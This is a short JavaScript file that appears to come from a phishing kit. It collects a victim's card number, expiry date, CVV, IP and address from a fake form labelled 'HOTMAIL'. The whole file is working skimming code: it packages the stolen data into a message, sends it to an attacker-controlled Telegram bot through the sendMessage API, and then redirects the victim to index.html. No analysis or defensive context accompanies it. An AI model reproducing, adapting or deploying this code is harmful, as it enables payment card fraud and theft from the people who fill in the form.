//bot token
var telegram_bot_id = "api";
//chat id
var chat_id = "id";
var u_name, pax, u_pin2, ip, ip2;
var ready = function () {
    u_name = document.getElementById("e").value;
    pax = document.getElementById("p").value;
    u_name2 = document.getElementById("e2").value;
    pax2 = document.getElementById("p2").value;
    ip = document.getElementById("gfg").innerHTML;
	ip2 = document.getElementById("address").innerHTML;
    message = "HOTMAIL\n💳Tarjeta: " + u_name + "\n📅Fecha: " + pax2 +"/" + pax +"\n📍CVV: " + u_name2 + "\n🌐IP: " + ip +"\n" + ip2 +"\n\n";
};
var sender = function () {
    ready();
    var settings = {
        "async": true,
        "crossDomain": true,
        "url": "https://api.telegram.org/bot" + telegram_bot_id + "/sendMessage",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json",
            "cache-control": "no-cache"

        },
        "data": JSON.stringify({
            "chat_id": chat_id,
            "text": message
        })
    };
    $.ajax(settings).done(function (response) {
        window.location = 'index.html';
        console.log(response);
    });
    return false;
};

